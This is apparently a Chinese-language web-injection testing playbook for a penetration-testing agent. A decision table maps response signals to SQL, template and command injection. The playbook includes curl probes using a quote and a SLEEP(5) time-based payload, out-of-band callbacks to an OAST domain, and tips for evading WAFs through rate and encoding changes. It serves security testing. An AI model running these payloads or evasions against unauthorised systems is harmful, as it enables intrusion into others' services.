## 决策表

| 信号 | 走哪条 | 期望观察 |
| --- | --- | --- |
| 真/假两值响应稳定分歧 | 布尔盲注 | 只换值、其余不变，长度或状态有固定差 |
| 报错原文回显 | 报错注入 | DBMS 错误串（函数名/括号/类型不匹配） |
| 可闭合、列数可推 | UNION | 可控列出现在响应固定位置 |
| 无回显、无差异 | 时间盲注 / OAST | 时延台阶（±1s）或 `OAST_DOMAIN` 回连 |
| 参数进模板渲染 | SSTI | `${7*7}` → `49`、`{{7*7}}` 一类算式求值 |
| 参数进系统调用 | 命令注入 | 分号/换行/`$()`/反引号触发副作用 |

## 最小可执行串

清单落盘后交给 runner 判读，不在对话里手工重发同一请求：

```json
[
  { "name": "sqli-true",  "cmd": "curl -sS -o /dev/null -w '%{http_code} %{size_download} %{time_total}' 'TARGET/ENDPOINT?PARAM=1'", "expect": "200", "why": "真值基线" },
  { "name": "sqli-false", "cmd": "curl -sS -o /dev/null -w '%{http_code} %{size_download} %{time_total}' 'TARGET/ENDPOINT?PARAM=1%27'", "expect": "diff:sqli-true", "why": "单引号对照" },
  { "name": "sqli-sleep", "cmd": "curl -sS -o /dev/null -w '%{time_total}' 'TARGET/ENDPOINT?PARAM=1%27%20AND%20SLEEP(5)--%20-'", "expect": "time>=5", "why": "时间盲注" }
]
```

```bash
node tools/scan-runner.mjs --file scan.json --target TARGET --rate 2
```

## 判据

- `hit`：对照组的 size/status/time 出现可复现固定差，且反向再测一次仍成立
- 假点：两值都 200、长度差 <1%、重复三次不一致 → 动态内容，换参数
- `unverified`：被 WAF 拦、超时、响应体为空 —— 记录拦截特征，不写"无漏洞"

## 失败分支

| 现象 | 下一步 |
| --- | --- |
| 403 / WAF 页 | 降到 1 rps，换编码（Unicode / 注释 / HPP），一次只改一个变量 |
| 缺参数导致响应一致 | 补齐 hidden 字段与 submit 参数后再测 |
| 全参数过滤 | 转 `rift-access`（越权/逻辑）或 `rift-recon` 换入口 |
| 时延不稳定 | 改带外：`OAST_DOMAIN` + DNS/HTTP 回连，不靠秒表 |
